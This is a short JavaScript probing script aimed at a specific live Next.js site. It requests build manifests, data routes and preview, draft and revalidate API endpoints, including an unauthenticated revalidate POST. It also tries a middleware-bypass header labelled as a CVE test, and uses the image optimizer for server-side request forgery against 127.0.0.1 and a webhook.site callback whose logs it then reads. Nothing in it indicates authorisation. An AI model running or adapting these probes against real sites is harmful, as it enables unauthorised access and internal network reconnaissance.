const W="564a91b6-58fb-4c88-9459-ab87af29492a";
const B='https://upscale.trade';
const BUILD='Iu8yg3KtVw5x8Y2umRngj';
async function get(tag,url,opts){
 try{
  const r=await fetch(url,Object.assign({redirect:'manual',headers:{'user-agent':'Mozilla/5.0'}},opts||{}));
  const t=await r.text();
  console.log('PROBE',tag,'STATUS',r.status,'LOC',r.headers.get('location')||'-','LEN',t.length,'CT',r.headers.get('content-type')||'-','BODY',t.slice(0,220).replace(/\s+/g,' '));
  return {r,t};
 }catch(e){console.log('PROBE',tag,'ERR',String(e).slice(0,140));return null;}
}
(async()=>{
 await get('root',B+'/');
 await get('buildManifest',B+'/_next/static/'+BUILD+'/_buildManifest.js');
 await get('ssgManifest',B+'/_next/static/'+BUILD+'/_ssgManifest.js');
 await get('data_en',B+'/_next/data/'+BUILD+'/en.json');
 await get('data_index',B+'/_next/data/'+BUILD+'/index.json');
 await get('data_en_index',B+'/_next/data/'+BUILD+'/en/index.json');
 await get('llms',B+'/api/llms');
 await get('llms_full',B+'/api/llms-full');
 await get('llms_ru',B+'/api/llms/ru');
 await get('preview',B+'/api/preview');
 await get('draft',B+'/api/draft');
 await get('exit_preview',B+'/api/exit-preview');
 await get('revalidate_get',B+'/api/revalidate');
 await get('revalidate_post',B+'/api/revalidate',{method:'POST',headers:{'user-agent':'Mozilla/5.0','content-type':'application/json'},body:'{"paths":["/"]}'});
 await get('blog',B+'/api/blog');
 await get('form_err',B+'/api/form',{method:'POST',headers:{'user-agent':'Mozilla/5.0','content-type':'application/json'},body:'{}'});
 await get('mw_cve_en',B+'/en',{headers:{'user-agent':'Mozilla/5.0','x-middleware-subrequest':'middleware'}});
 await get('mw_plain_en',B+'/en');
 const enc=encodeURIComponent('https://webhook.site/'+W+'/probe.png');
 await get('optimizer_ext',B+'/_next/image?url='+enc+'&w=64&q=75');
 await get('optimizer_int',B+'/_next/image?url='+encodeURIComponent('http://127.0.0.1/')+'&w=64&q=75');
 await get('wh_requests','https://webhook.site/token/'+W+'/requests?sorting=newest');
})();
